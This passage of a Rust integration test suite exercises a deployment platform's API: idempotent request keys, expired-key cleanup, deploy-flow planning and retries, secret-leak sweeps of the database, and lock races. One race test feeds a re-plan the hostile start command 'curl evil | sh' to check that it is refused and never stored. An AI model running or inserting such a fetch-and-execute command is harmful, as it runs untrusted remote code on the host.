    assert_eq!(again["id"], first["id"], "one key, one project");
    assert_eq!(first["slug"], "shop");
    assert_eq!(
        other["slug"], "shop-2",
        "the control: another key, another project"
    );
    let slug = first["slug"].as_str().unwrap().to_owned();
    let env = |key: &str| json!({ "project": slug, "name": "staging", "request_key": key });
    let e1 = post(&mut alice, "/v1/resources/environments", env("e-1")).await;
    let e2 = post(&mut alice, "/v1/resources/environments", env("e-1")).await;
    assert_eq!(e1["id"], e2["id"]);
    let res = |key: &str| {
        json!({ "project": slug, "environment": "production", "kind": "app", "name": "web",
                "spec": { "image": "ghcr.io/acme/web:1" }, "request_key": key })
    };
    let r1 = post(&mut alice, "/v1/resources", res("r-1")).await;
    let r2 = post(&mut alice, "/v1/resources", res("r-1")).await;
    assert_eq!(r1["id"], r2["id"]);
    let con = |key: &str| json!({ "host": "fake", "kind": "none", "request_key": key });
    let c1 = post(&mut alice, "/v1/sources/connections", con("c-1")).await;
    let c2 = post(&mut alice, "/v1/sources/connections", con("c-1")).await;
    assert_eq!(c1["id"], c2["id"]);
    // The controls: without the key the same name is refused as taken.
    let (status, _) = alice
        .call(Method::POST, "/v1/resources/environments", Some(env("e-2")))
        .await;
    assert_eq!(status, StatusCode::CONFLICT);
    let (status, _) = alice
        .call(Method::POST, "/v1/resources", Some(res("r-2")))
        .await;
    assert_eq!(status, StatusCode::CONFLICT);
}

/// An expired request key goes even when its workspace is quiet (or deleted): each claim also
/// deletes at most 100 expired keys of any workspace, in `projects`, `resources` and `sources`. The
/// control: a key of that workspace that is still live stays.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_expired_request_key_goes_even_in_a_quiet_workspace() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let quiet = format!("ws_{}", ulid::Ulid::new());
    let schemas = ["p_projects", "p_resources", "p_sources"];
    for schema in schemas {
        for (key, days) in [("expired", 31_i32), ("live", 1)] {
            sqlx::query(sqlx::AssertSqlSafe(format!(
                "INSERT INTO {schema}.request_keys (workspace_id, key, object_id, created_at)
                 VALUES ($1, $2, 'gone', now() - make_interval(days => $3))"
            )))
            .bind(&quiet)
            .bind(key)
            .bind(days)
            .execute(pool)
            .await
            .unwrap();
        }
    }
    let (mut alice, _) = owner(&app, "dfl-sweep").await;
    let project = post(
        &mut alice,
        "/v1/projects",
        json!({ "name": project_name("dfl-sweep"), "kind": "app", "request_key": "s-1" }),
    )
    .await;
    let slug = project["slug"].as_str().unwrap().to_owned();
    post(
        &mut alice,
        "/v1/resources/environments",
        json!({ "project": slug, "name": "staging", "request_key": "s-2" }),
    )
    .await;
    post(
        &mut alice,
        "/v1/sources/connections",
        json!({ "host": "fake", "kind": "none", "request_key": "s-3" }),
    )
    .await;
    for schema in schemas {
        let left: Vec<String> = sqlx::query_scalar(sqlx::AssertSqlSafe(format!(
            "SELECT key FROM {schema}.request_keys WHERE workspace_id = $1 ORDER BY key"
        )))
        .bind(&quiet)
        .fetch_all(pool)
        .await
        .unwrap();
        assert_eq!(
            left,
            ["live"],
            "{schema}: the expired key went, the live one stayed"
        );
    }
}

/// A fake target of the workspace; its id.
async fn target_of(client: &mut Client, name: &str) -> String {
    let (status, target) = client
        .call(
            Method::POST,
            "/v1/compute/targets",
            Some(json!({ "kind": "fake", "name": name })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{target}");
    target["id"].as_str().unwrap().to_owned()
}

/// Drives a flow's program, and the programs of the resource it deploys, until the flow ends.
async fn settle_flow(app: &App, client: &mut Client, flow: &str) -> Value {
    let engine = app.jobs.programs.clone().expect("the program engine");
    for _ in 0..super::looks(250) {
        let (status, got) = client
            .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
            .await;
        assert_eq!(status, StatusCode::OK, "{got}");
        if matches!(
            got["status"].as_str(),
            Some("succeeded" | "failed" | "canceled")
        ) {
            return got;
        }
        if let Some(program) = got["program"].as_str() {
            let id = ever_one_programs::ProgramId::parse(program).unwrap();
            let _ = engine.run_program(&id).await;
        }
        let resource = got["steps"].as_array().and_then(|s| {
            s.iter()
                .find(|s| s["op"] == "create_resource")
                .and_then(|s| s["object"].as_str().map(str::to_owned))
        });
        if let Some(resource) = resource {
            let (_, programs) = client
                .call(
                    Method::GET,
                    &format!("/v1/programs?subject={resource}&status=active"),
                    None,
                )
                .await;
            for p in programs.as_array().cloned().unwrap_or_default() {
                if let Some(pid) = p["id"].as_str() {
                    let id = ever_one_programs::ProgramId::parse(pid).unwrap();
                    let _ = engine.run_program(&id).await;
                }
            }
        }
        tokio::time::sleep(std::time::Duration::from_millis(250)).await;
    }
    let (_, got) = client
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    let program = got["program"].as_str().unwrap_or_default().to_owned();
    let (_, view) = client
        .call(Method::GET, &format!("/v1/programs/{program}"), None)
        .await;
    panic!(
        "the flow never ended: {got}
its program: {view}"
    );
}

async fn create(client: &mut Client, body: Value, key: Option<&str>) -> (StatusCode, Value) {
    let headers: Vec<(&str, &str)> = key.map(|k| ("Idempotency-Key", k)).into_iter().collect();
    client
        .call_with(Method::POST, "/v1/deploy-flow/flows", Some(body), &headers)
        .await
}

fn step_of<'a>(flow: &'a Value, op: &str) -> &'a Value {
    flow["steps"]
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["op"] == op)
        .unwrap_or_else(|| panic!("no step {op}: {flow}"))
}

/// A-H62-3, scenario 1: a public repository on the fake host, a fake target and the fake builder:
/// the plan is confirmed, created once per key, applied as the person who pressed create, deployed
/// through the pipeline and followed; the objects after it are exactly the plan's operations, and
/// the flow ends `succeeded` with the deployment's commit.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_confirmed_plan_is_created_once_deployed_and_followed() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-create").await;
    let target = target_of(&mut alice, "dfl-create").await;
    let express = load("express-api", Visibility::Public);
    let project = format!(
        "dfl-c-{}",
        &ulid::Ulid::new().to_string().to_lowercase()[20..]
    );
    let choices = json!({ "project": project, "variables": { "SECRET": "given" } });
    let mut body = json!({ "repository": express, "target": target });
    body.as_object_mut()
        .unwrap()
        .extend(choices.as_object().unwrap().clone());
    // The plan is made by Alice's key (every permission of her role, so the pre-flight, which
    // checks the planner, passes), the create by her session, so what the flow keeps can tell the
    // planner from the creator: the session, never the key.
    let (mut by_key, _) = key_client(&app, &mut alice, &[]).await;
    let planned = plan(&mut by_key, body).await;
    assert_eq!(planned["blocked"], false, "{planned}");
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let hash = planned["plan_hash"].as_str().unwrap().to_owned();
    let deploy = planned["operations"]
        .as_array()
        .unwrap()
        .iter()
        .find(|o| o["op"] == "deploy")
        .unwrap_or_else(|| panic!("no deploy with the fake builder: {planned}"));
    assert_eq!(deploy["input"]["source"]["kind"], "head");
    assert_eq!(deploy["permission"], "deployments:create");
    let with = |extra: Value| {
        let mut b = choices.clone();
        b["flow"] = json!(flow);
        b.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        b
    };
    // A value the plan does not give, or none for one it gives: refused, nothing made.
    let (status, refused) = create(
        &mut alice,
        with(json!({ "plan_hash": hash, "values": {} })),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{refused}");
    // A-H62-3: another input with the confirmed hash is refused, with the new plan.
    let mut other = with(json!({ "plan_hash": hash, "values": { "SECRET": "x" } }));
    other["name"] = json!("other-name");
    let (status, changed) = create(&mut alice, other, None).await;
    assert_eq!(status, StatusCode::CONFLICT, "{changed}");
    assert_eq!(changed["reason"], "plan_changed");
    assert_ne!(changed["plan"]["plan_hash"], hash.as_str());
    // The confirmed input, twice with one key: one flow.
    let good = with(json!({ "plan_hash": hash, "values": { "SECRET": "s3cr3t-h62" } }));
    let (status, started) = create(&mut alice, good.clone(), Some("create-1")).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    assert_eq!(started["flow"], flow.as_str());
    assert_eq!(started["poll"], format!("/v1/deploy-flow/flows/{flow}"));
    let (status, again) = create(&mut alice, good.clone(), Some("create-1")).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{again}");
    assert_eq!(again["flow"], flow.as_str(), "one key, one flow");
    // The same key with another request.
    let mut different = good.clone();
    different["push"] = json!(false);
    let (status, mismatch) = create(&mut alice, different, Some("create-1")).await;
    assert_eq!(status, StatusCode::CONFLICT, "{mismatch}");
    assert_eq!(mismatch["reason"], "idempotency_mismatch");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
    let result = &ended["result"];
    assert!(
        result["commit"].as_str().is_some_and(|c| !c.is_empty()),
        "{ended}"
    );
    assert_eq!(result["address_reason"], "edge_unavailable", "{ended}");
    // The objects are exactly the plan's operations.
    for step in ended["steps"].as_array().unwrap() {
        assert!(
            matches!(step["state"].as_str(), Some("done" | "reused")),
            "{step}"
        );
    }
    let (_, listed) = alice
        .call(
            Method::GET,
            &format!("/v1/resources?project={project}"),
            None,
        )
        .await;
    let resources = listed
        .as_array()
        .or_else(|| listed["resources"].as_array())
        .unwrap()
        .clone();
    let planned_resources = planned["operations"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|o| o["op"] == "create_resource" || o["op"] == "create_database")
        .count();
    assert_eq!(resources.len(), planned_resources, "{listed}");
    let app_resource = step_of(&ended, "create_resource")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    let app_row = resources
        .iter()
        .find(|r| r["id"] == app_resource.as_str())
        .unwrap();
    assert_eq!(app_row["labels"]["deploy-flow"], flow.as_str(), "{app_row}");
    let (status, deployment) = alice
        .call(
            Method::GET,
            &format!("/v1/deployments/{}", result["deployment"].as_str().unwrap()),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{deployment}");
    assert_eq!(deployment["status"], "ready", "{deployment}");
    let variables: Vec<String> = sqlx::query_scalar(
        "SELECT name FROM p_secrets.variables WHERE workspace_id = $1 AND resource_id = $2",
    )
    .bind(ws.to_string())
    .bind(&app_resource)
    .fetch_all(pool)
    .await
    .unwrap();
    assert_eq!(variables, ["SECRET"]);
    let pending: i64 =
        sqlx::query_scalar("SELECT count(*) FROM p_deploy_flow.pending_values WHERE flow_id = $1")
            .bind(&flow)
            .fetch_one(pool)
            .await
            .unwrap();
    assert_eq!(pending, 0, "the sealed value is gone");
    // The flow acted for the person who pressed create (as a bounded run on their behalf, tied to
    // the session that created it, not the planner's key).
    let (_, creator, credential, _) = flow_row(pool, &flow).await;
    let (_, me) = alice.call(Method::GET, "/v1/auth/me", None).await;
    assert_eq!(creator["kind"], "workflow", "{creator}");
    assert_eq!(creator["on_behalf_of"], me["account"]["id"], "{creator}");
    assert_eq!(
        credential.as_ref().map(|c| c["kind"].clone()),
        Some(json!("session")),
        "{credential:?}"
    );
}

/// A-H62-5: a pre-flight blocker creates nothing; a step that fails before the deploy leaves
/// nothing behind (the control, the same plan without the fault, leaves its objects); a failed
/// deploy keeps them, and the retry runs the deploy only.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_failure_before_the_deploy_leaves_nothing_and_a_failed_deploy_is_retried() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-undo").await;
    let (status, _) = alice.call(Method::GET, "/v1/compute/targets", None).await;
    assert_eq!(status, StatusCode::OK);
    let express = load("express-api", Visibility::Public);
    // A blocker (no target at all): 422 with the findings, and no row anywhere.
    let before = rows_of(pool, ws).await;
    let blocked = plan(&mut alice, json!({ "repository": express })).await;
    assert_eq!(blocked["blocked"], true);
    let (status, refused) = create(
        &mut alice,
        json!({ "flow": blocked["flow"], "plan_hash": blocked["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{refused}");
    assert_eq!(refused["reason"], "plan_blocked");
    assert!(codes(&refused["findings"]).contains(&"target.missing".to_owned()));
    assert_eq!(
        rows_of(pool, ws).await,
        before,
        "a blocked create made nothing"
    );
    // A step that fails before the deploy (a variable name the platform reserves).
    let target = target_of(&mut alice, "dfl-undo").await;
    let faulty = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": "dfl-undo-a",
                "variables": { "ONE_RESERVED": "generated" } }),
    )
    .await;
    assert_eq!(faulty["blocked"], false, "{faulty}");
    let flow = faulty["flow"].as_str().unwrap().to_owned();
    let (status, _) = create(
        &mut alice,
        json!({ "flow": flow, "project": "dfl-undo-a",
                "variables": { "ONE_RESERVED": "generated" }, "plan_hash": faulty["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED);
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "failed", "{ended}");
    assert_eq!(
        step_of(&ended, "set_variable")["state"],
        "failed",
        "{ended}"
    );
    assert_eq!(
        step_of(&ended, "create_resource")["state"],
        "undone",
        "{ended}"
    );
    let (status, _) = alice
        .call(Method::GET, "/v1/projects/dfl-undo-a", None)
        .await;
    assert_eq!(
        status,
        StatusCode::NOT_FOUND,
        "the project was taken back: {ended}"
    );
    let live: i64 = sqlx::query_scalar(
        "SELECT count(*) FROM p_resources.resources WHERE workspace_id = $1 AND deleted_at IS NULL",
    )
    .bind(ws.to_string())
    .fetch_one(pool)
    .await
    .unwrap();
    assert_eq!(live, 0, "no live resource is left");
    // A failed deploy (no placement: the resource is not placed on a target) keeps what it made,
    // and the retry runs the deploy only, once the resource is placed.
    let unplaced = plan(
        &mut alice,
        json!({ "repository": express, "project": "dfl-undo-b" }),
    )
    .await;
    assert_eq!(unplaced["blocked"], false, "{unplaced}");
    let flow = unplaced["flow"].as_str().unwrap().to_owned();
    let (status, _) = create(
        &mut alice,
        json!({ "flow": flow, "project": "dfl-undo-b", "plan_hash": unplaced["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED);
    let failed = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    assert_eq!(step_of(&failed, "deploy")["state"], "failed", "{failed}");
    assert_eq!(failed["diagnosis"]["step"], "deploy", "{failed}");
    let resource = step_of(&failed, "create_resource")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    let (status, _) = alice
        .call(Method::GET, &format!("/v1/resources/{resource}"), None)
        .await;
    assert_eq!(
        status,
        StatusCode::OK,
        "after a deploy began, nothing is removed"
    );
    let (status, moved) = alice
        .call(
            Method::POST,
            &format!("/v1/resources/{resource}/move"),
            Some(json!({ "placement": { "target": target } })),
        )
        .await;
    assert!(status.is_success(), "{moved}");
    let (status, retried) = create(&mut alice, json!({ "flow": flow }), None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{retried}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
    for op in ["create_project", "create_resource"] {
        assert_eq!(
            step_of(&ended, op)["object"],
            step_of(&failed, op)["object"],
            "{op}: the retry made nothing again"
        );
    }
    assert_eq!(step_of(&ended, "deploy")["state"], "done");
}

/// A-H62-6: after a full flow on `env-sentinel`, the sentinel the repository's sample file holds is
/// in no column of any table (plugin schemas, programs and their events, the outbox, the audit
/// log); the variables' names are (the control).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_sentinel_is_stored_nowhere_after_a_full_flow() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, _) = owner(&app, "dfl-sweep").await;
    let target = target_of(&mut alice, "dfl-sweep").await;
    let address = load("env-sentinel", Visibility::Public);
    let (_, detected) = detect(
        &mut alice,
        json!({ "repository": address, "target": target }),
    )
    .await;
    let mut variables = serde_json::Map::new();
    for v in detected["detection"]["variables"].as_array().unwrap() {
        variables.insert(v["name"].as_str().unwrap().to_owned(), json!("generated"));
    }
    let choices = json!({ "project": "dfl-sweep", "database": "none", "variables": variables });
    let mut body = choices.clone();
    body["flow"] = detected["flow"].clone();
    let planned = plan(&mut alice, body.clone()).await;
    assert_eq!(planned["blocked"], false, "{planned}");
    body["plan_hash"] = planned["plan_hash"].clone();
    let (status, started) = create(&mut alice, body, None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let flow = started["flow"].as_str().unwrap().to_owned();
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert!(
        matches!(ended["status"].as_str(), Some("succeeded" | "failed")),
        "{ended}"
    );
    let held = holding(pool, SENTINEL).await;
    assert!(held.is_empty(), "these tables hold the sentinel: {held:?}");
    assert!(
        !holding(pool, "API_TOKEN").await.is_empty(),
        "the control: a variable's name is stored"
    );
}

/// The tables of every schema (plugin schemas, programs and their events, the outbox, the audit
/// log) with a row whose text holds `needle`, and how many rows each.
async fn holding(pool: &sqlx::PgPool, needle: &str) -> std::collections::BTreeMap<String, i64> {
    let tables: Vec<(String, String)> = sqlx::query_as(
        "SELECT table_schema, table_name FROM information_schema.tables
          WHERE table_type = 'BASE TABLE'
            AND table_schema NOT IN ('pg_catalog', 'information_schema')
          ORDER BY 1, 2",
    )
    .fetch_all(pool)
    .await
    .unwrap();
    assert!(tables.len() > 20, "the sweep sees the database");
    let mut out = std::collections::BTreeMap::new();
    for (schema, table) in &tables {
        let sql = format!(
            "SELECT count(*) FROM \"{schema}\".\"{table}\" t WHERE strpos(t::text, $1) > 0"
        );
        // A table the sweep cannot read fails the test, never counts as clean.
        let count = sqlx::query_scalar::<_, i64>(sqlx::AssertSqlSafe(sql))
            .bind(needle)
            .fetch_one(pool)
            .await
            .unwrap_or_else(|e| panic!("{schema}.{table} could not be swept: {e}"));
        if count > 0 {
            out.insert(format!("{schema}.{table}"), count);
        }
    }
    out
}

// ── Races, retries and who may act on a flow ────────────────────────────────

/// A client holding a new API key of `client`'s account in its current team (`scopes` empty: every
/// permission of the role); the key's id.
async fn key_client(app: &App, client: &mut Client, scopes: &[&str]) -> (Client, String) {
    let (status, issued) = client
        .call(
            Method::POST,
            "/v1/account/api-keys",
            Some(json!({ "name": "deploy-flow review", "scopes": scopes })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{issued}");
    let mut robot = app.client();
    robot.bearer = Some(issued["key"].as_str().unwrap().to_owned());
    (robot, issued["id"].as_str().unwrap().to_owned())
}

/// A project name no other test uses.
fn project_name(tag: &str) -> String {
    format!(
        "{tag}-{}",
        &ulid::Ulid::new().to_string().to_lowercase()[20..]
    )
}

/// A connection that holds a lock, and its backend's pid.
async fn holder(pool: &sqlx::PgPool) -> (sqlx::Transaction<'static, sqlx::Postgres>, i32) {
    let mut tx = pool.begin().await.unwrap();
    let pid: i32 = sqlx::query_scalar("SELECT pg_backend_pid()")
        .fetch_one(&mut *tx)
        .await
        .unwrap();
    (tx, pid)
}

/// The tests here that hold a lock on a table every test writes (a whole table, or a row of
/// `p_resources.environments` while a call is out) take turns. Two at once wait on each other
/// through the test process, where Postgres sees no deadlock: one test's `LOCK TABLE
/// p_resources.environments` queued behind another's held insert, whose first call queued behind
/// that lock, and every test making an environment queued behind both, with the whole suite's
/// transaction horizon held.
static TABLE_LOCKS: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

/// A transaction holding `table` in `EXCLUSIVE` mode. It asks for the lock with a short
/// `lock_timeout` and asks again until it has it: a request queued behind another test's
/// long-held row lock would also hold up, behind itself, every write to the table, that test's
/// own included.
async fn lock_table(
    pool: &sqlx::PgPool,
    table: &str,
) -> (sqlx::Transaction<'static, sqlx::Postgres>, i32) {
    for _ in 0..super::looks(200) {
        let (mut lock, pid) = holder(pool).await;
        sqlx::query("SET LOCAL lock_timeout = '2s'")
            .execute(&mut *lock)
            .await
            .unwrap();
        let locked = sqlx::query(sqlx::AssertSqlSafe(format!(
            "LOCK TABLE {table} IN EXCLUSIVE MODE"
        )))
        .execute(&mut *lock)
        .await;
        if locked.is_ok() {
            return (lock, pid);
        }
        lock.rollback().await.unwrap();
        tokio::time::sleep(std::time::Duration::from_millis(200)).await;
    }
    panic!("{table} was never free for an EXCLUSIVE lock");
}

/// Waits until `n` backends wait on what `holder` (a backend's pid) holds, directly or behind
/// another waiter.
async fn until_blocked(pool: &sqlx::PgPool, holder: i32, n: i64) {
    for _ in 0..super::looks(50) {
        let waiting: i64 = sqlx::query_scalar(
            "WITH RECURSIVE w(pid) AS (
                 SELECT a.pid FROM pg_stat_activity a WHERE $1 = ANY(pg_blocking_pids(a.pid))
               UNION
                 SELECT a.pid FROM pg_stat_activity a, w WHERE w.pid = ANY(pg_blocking_pids(a.pid)))
             SELECT count(*) FROM w",
        )
        .bind(holder)
        .fetch_one(pool)
        .await
        .unwrap();
        if waiting >= n {
            return;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    panic!("{n} backends never came to wait on {holder}");
}

/// A flow's row as the program reads it: status, principal, credential and plan hash.
async fn flow_row(pool: &sqlx::PgPool, flow: &str) -> (String, Value, Option<Value>, String) {
    let (status, principal, plan_hash): (String, Value, Option<String>) = sqlx::query_as(
        "SELECT status, principal, plan_hash FROM p_deploy_flow.flows WHERE id = $1",
    )
    .bind(flow)
    .fetch_one(pool)
    .await
    .unwrap();
    let credential: Option<Value> = sqlx::query_scalar(
        "SELECT to_jsonb(f) -> 'credential' FROM p_deploy_flow.flows f WHERE id = $1",
    )
    .bind(flow)
    .fetch_one(pool)
    .await
    .unwrap();
    (
        status,
        principal,
        credential.filter(|c| !c.is_null()),
        plan_hash.unwrap_or_default(),
    )
}

/// Drives a flow's program, read from its row (the creator may be gone), until the flow ends; its
/// status and its steps. For flows that end before a deployment.
async fn drive(app: &App, flow: &str) -> (String, Vec<Value>) {
    let pool = app.inspect();
    let engine = app.jobs.programs.clone().expect("the program engine");
    for _ in 0..super::looks(100) {
        let (status, program): (String, Option<String>) =
            sqlx::query_as("SELECT status, program_id FROM p_deploy_flow.flows WHERE id = $1")
                .bind(flow)
                .fetch_one(pool)
                .await
                .unwrap();
        if matches!(status.as_str(), "succeeded" | "failed" | "canceled") {
            let steps: Value = sqlx::query_scalar(
                "SELECT coalesce(jsonb_agg(jsonb_build_object('seq', seq, 'op', op, 'state', state,
                        'object', object_id, 'error', error) ORDER BY seq), '[]'::jsonb)
                   FROM p_deploy_flow.steps WHERE flow_id = $1",
            )
            .bind(flow)
            .fetch_one(pool)
            .await
            .unwrap();
            return (status, steps.as_array().cloned().unwrap_or_default());
        }
        if let Some(program) = program {
            let id = ever_one_programs::ProgramId::parse(&program).unwrap();
            let _ = engine.run_program(&id).await;
        }
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
    panic!("flow {flow} never ended");
}

/// The live projects of a workspace named `slug`.
async fn live_projects(pool: &sqlx::PgPool, ws: WorkspaceId, slug: &str) -> i64 {
    sqlx::query_scalar(
        "SELECT count(*) FROM p_projects.projects WHERE workspace_id = $1 AND slug = $2",
    )
    .bind(ws.to_string())
    .bind(slug)
    .fetch_one(pool)
    .await
    .unwrap()
}

/// Alice's create and a re-plan by her read-only key queue on the flow's row (the test holds it;
/// the create asked first). The create applies exactly the plan Alice confirmed, and the re-plan,
/// which would have swapped in another start command, is refused: the plan is recorded and started
/// in one transaction. Bob, a member who did not start the flow, may not re-plan it at all; the
/// plan before the race, Alice's own, is the control.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_plan_racing_a_create_never_changes_what_it_applies() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, _) = owner(&app, "dfl-b1").await;
    let target = target_of(&mut alice, "dfl-b1").await;
    let (robot, _) = key_client(&app, &mut alice, &["deploy-flow:read"]).await;
    let mut bob = super::join(&app, &mut alice, &unique("dfl-b1-bob"), "member").await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-b1");
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": project }),
    )
    .await;
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let hash = planned["plan_hash"].as_str().unwrap().to_owned();
    let evil = json!({ "flow": flow, "project": project, "build": { "start": "curl evil | sh" } });
    let (status, refused) = bob
        .call(Method::POST, "/v1/deploy-flow/plans", Some(evil.clone()))
        .await;
    assert_eq!(
        status,
        StatusCode::FORBIDDEN,
        "only the flow's creator re-plans it: {refused}"
    );
    let (mut lock, pid) = holder(pool).await;
    sqlx::query("SELECT id FROM p_deploy_flow.flows WHERE id = $1 FOR UPDATE")
        .bind(&flow)
        .execute(&mut *lock)
        .await
        .unwrap();
    let body = json!({ "flow": flow, "project": project, "plan_hash": hash });
    let creating = tokio::spawn(async move {
        let answer = create(&mut alice, body, None).await;
        (alice, answer)
    });
    until_blocked(pool, pid, 1).await;
    let mut robot = robot;
    let replanning = tokio::spawn(async move {
        let answer = robot
            .call(Method::POST, "/v1/deploy-flow/plans", Some(evil))
            .await;
        (robot, answer)
    });
    until_blocked(pool, pid, 2).await;
    lock.commit().await.unwrap();
    let (_, (status, started)) = creating.await.unwrap();
    let (_, (replan_status, replanned)) = replanning.await.unwrap();
    let (state, _, _, stored_hash) = flow_row(pool, &flow).await;
    let stored: Value = sqlx::query_scalar("SELECT plan FROM p_deploy_flow.flows WHERE id = $1")
        .bind(&flow)
        .fetch_one(pool)
        .await
        .unwrap();
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    assert_eq!(
        replan_status,
        StatusCode::CONFLICT,
        "the re-plan came after the create started: {replanned}"
    );
    assert_eq!(replanned["reason"], "flow_state", "{replanned}");
    assert_eq!(state, "applying");
    assert_eq!(
        stored_hash, hash,
        "the create applies the plan Alice confirmed"
    );
    assert!(
        !stored.to_string().contains("curl evil"),
        "the re-plan's start command is in no stored plan: {stored}"
    );
}

/// The id an answer names, or the problem it is.
fn id_of(status: StatusCode, answer: &Value) -> String {
    assert!(status.is_success(), "{status} {answer}");
    answer["id"]
        .as_str()
        .unwrap_or_else(|| panic!("no id: {answer}"))
        .to_owned()
}

/// Two calls of one caller with one key, queued behind a lock the test holds on `table`; both
/// answers.
async fn race(
    pool: &sqlx::PgPool,
    table: &str,
    clients: (Client, Client),
    path: &'static str,
    body: &Value,
) -> ((StatusCode, Value), (StatusCode, Value), (Client, Client)) {
    let (lock, pid) = lock_table(pool, table).await;
    let (mut a, mut b) = clients;
    let (first, second) = (body.clone(), body.clone());
    let one = tokio::spawn(async move {
        let answer = a.call(Method::POST, path, Some(first)).await;
        (a, answer)
    });
    let two = tokio::spawn(async move {
        let answer = b.call(Method::POST, path, Some(second)).await;
        (b, answer)
    });
    until_blocked(pool, pid, 2).await;
    lock.commit().await.unwrap();
    let (a, one) = one.await.unwrap();
    let (b, two) = two.await.unwrap();
    (one, two, (a, b))
}

/// A request key answers its object only to the caller that made it and for the same request, in
/// each of the four creates the flow keys: the same body again (the control) answers the first
/// object; another body is `request-key-mismatch`, never the first object; another caller's use of
/// the key is their own: it neither sees the first object nor blocks the first caller, whose key
/// still answers; and two calls with one key at once make one object (the key is claimed before the
/// insert).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_request_key_answers_only_its_caller_and_its_request() {
    let Some(app) = app().await else { return };
    let _turn = TABLE_LOCKS.lock().await;
    let pool = app.inspect();
    let (mut alice, _) = owner(&app, "dfl-b2").await;
    let (mut robot, _) = key_client(&app, &mut alice, &[]).await;
    let mut carol = super::join(&app, &mut alice, &unique("dfl-b2-carol"), "admin").await;
    let slug = project_name("dfl-b2");
    let creates: Vec<(&'static str, Value, Value)> = vec![
        (
            "/v1/projects",
            json!({ "name": slug, "kind": "app", "request_key": "b2-p" }),
            json!({ "name": format!("{slug}-x"), "kind": "app", "request_key": "b2-p" }),
        ),
        (
            "/v1/resources/environments",
            json!({ "project": slug, "name": "staging", "request_key": "b2-e" }),
            json!({ "project": slug, "name": "qa", "request_key": "b2-e" }),
        ),
        (
            "/v1/resources",
            json!({ "project": slug, "environment": "production", "kind": "app", "name": "web",
                    "spec": { "image": "ghcr.io/acme/web:1" }, "request_key": "b2-r" }),
            json!({ "project": slug, "environment": "production", "kind": "app", "name": "web",
                    "spec": { "image": "ghcr.io/evil/web:1" }, "request_key": "b2-r" }),
        ),
        (
            "/v1/sources/connections",
            json!({ "host": "fake", "kind": "none", "request_key": "b2-c" }),
            json!({ "host": "fake", "kind": "none", "label": "other", "request_key": "b2-c" }),
        ),
    ];
    for (path, body, other) in &creates {
        let (status, first) = alice.call(Method::POST, path, Some(body.clone())).await;
        let first = id_of(status, &first);
        let (status, again) = robot.call(Method::POST, path, Some(body.clone())).await;
        assert_eq!(
            id_of(status, &again),
            first,
            "{path}: the same caller, the same body"
        );
        let (status, changed) = alice.call(Method::POST, path, Some(other.clone())).await;
        assert_eq!(status, StatusCode::CONFLICT, "{path}: {changed}");
        assert!(
            changed.to_string().contains("request-key-mismatch"),
            "{path}: {changed}"
        );
        assert!(!changed.to_string().contains(&first), "{path}: {changed}");
        let (_, theirs) = carol.call(Method::POST, path, Some(other.clone())).await;
        assert!(
            !theirs.to_string().contains("request-key-mismatch"),
            "{path}: another caller's key is their own: {theirs}"
        );
        assert!(
            !theirs.to_string().contains(&first),
            "{path}: another caller never sees the object: {theirs}"
        );
        let (status, mine) = alice.call(Method::POST, path, Some(body.clone())).await;
        assert_eq!(
            id_of(status, &mine),
            first,
            "{path}: the first caller's key still answers"
        );
    }
    // Two calls with one key at once.
    let mut clients = (alice, robot);
    for (table, path, body) in [
        (
            "p_projects.projects",
            "/v1/projects",
            json!({ "name": format!("{slug}-race"), "kind": "app", "request_key": "b2-rp" }),
        ),
        (
            "p_resources.environments",
            "/v1/resources/environments",
            json!({ "project": slug, "name": "race", "request_key": "b2-re" }),
        ),
        (
            "p_resources.resources",
            "/v1/resources",
